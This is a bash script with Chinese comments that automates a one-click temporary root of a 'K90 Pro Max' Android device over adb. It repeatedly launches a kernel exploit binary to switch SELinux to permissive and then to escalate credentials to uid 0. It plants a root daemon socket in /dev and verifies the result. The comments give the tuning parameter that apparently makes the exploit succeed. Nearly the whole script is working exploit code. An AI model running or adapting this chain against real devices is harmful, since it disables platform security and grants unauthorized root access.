#!/usr/bin/env bash
# run.sh —— K90 Pro Max 免解锁临时 root 一键复现
#
# 前提：设备已 adb 授权，/data/local/tmp 下有 e98260（从 com.k90.root APK 解出）、
#       su_min（本仓库编译）、k90app-sh/ksud。
#
# 关键参数只有一个：--pcp-prime 65536。
# 原版 APP 用 8192，目标是 order-1 页而 pcp 只管理 order-0，drained 恒为 0，
# 这是原版必败的原因。提到 65536 后 perf 才能 EXACT HIT。
set -u

ADB="${ADB:-adb}"
E=/data/local/tmp/e98260
SU=/data/local/tmp/su_min
PCP=65536
LOG=/dev/k90root.log

say() { echo "[$(date +%H:%M:%S)] $*"; }
enforce() { $ADB shell "cat /sys/fs/selinux/enforce" 2>/dev/null | tr -d '\r'; }

cleanup() {
    for p in $($ADB shell "ps -A -o PID,NAME | grep -w e98260 | awk '{print \$1}'" | tr -d '\r'); do
        $ADB shell "kill -9 $p" >/dev/null 2>&1
    done
    sleep 3
}

# 阶段一：SELinux -> Permissive
stage_selinux() {
    for i in 1 2 3 4; do
        say "selinux 第 $i 次"
        $ADB shell "$E --target selinux --vmas 50000 --attempts 12 --fillers 4096 \
            --prefix 1 --churn 512 --pcp-prime $PCP --aio 8192 > /data/local/tmp/s.log 2>&1 &" >/dev/null 2>&1
        sleep 130
        if [ "$(enforce)" = "0" ]; then say "permissive OK"; return 0; fi
        cleanup
    done
    return 1
}

# 阶段二：cred -> uid 0，并在同一窗口内起 su_min
stage_cred() {
    cat > /tmp/k90cmds.sh <<'EOS'
LOG=/dev/k90root.log
rm -f /dev/.k90d2 /dev/k90d.log
id > $LOG 2>&1
echo "enforce=$(cat /sys/fs/selinux/enforce)" >> $LOG 2>&1
cp /data/local/tmp/su_min /dev/su_min 2>>$LOG
chmod 755 /dev/su_min
setsid /dev/su_min --serve --sock /dev/.k90d2 >> /dev/k90d.log 2>&1 &
sleep 3
ls -l /dev/.k90d2 >> $LOG 2>&1
/dev/su_min --sock /dev/.k90d2 --cmd 'id; getenforce' >> $LOG 2>&1
echo DONE >> $LOG
EOS
    $ADB push /tmp/k90cmds.sh /data/local/tmp/k90cmds.sh >/dev/null 2>&1

    for i in 1 2 3 4 5; do
        say "cred 第 $i 次"
        $ADB shell "$E --target cred --vmas 50000 --attempts 12 --fillers 4096 \
            --prefix 1 --churn 512 --pcp-prime $PCP --aio 8192 \
            < /data/local/tmp/k90cmds.sh > /data/local/tmp/c.log 2>&1 &" >/dev/null 2>&1
        sleep 130
        if $ADB shell "grep -q DONE $LOG" 2>/dev/null; then say "命中"; return 0; fi
        cleanup
    done
    return 1
}

verify() {
    say "验收"
    $ADB shell "/dev/su_min --sock /dev/.k90d2 --cmd 'id; getenforce; grep Cap /proc/self/status'" 2>&1
    $ADB shell "ps -A -o PID,PPID,UID,NAME | grep -w su_min | head -1"
}

case "${1:-all}" in
    selinux) stage_selinux && verify ;;
    cred)    stage_cred && verify ;;
    verify)  verify ;;
    all)     stage_selinux && stage_cred && verify ;;
    *) echo "用法: $0 {selinux|cred|verify|all}"; exit 2 ;;
esac
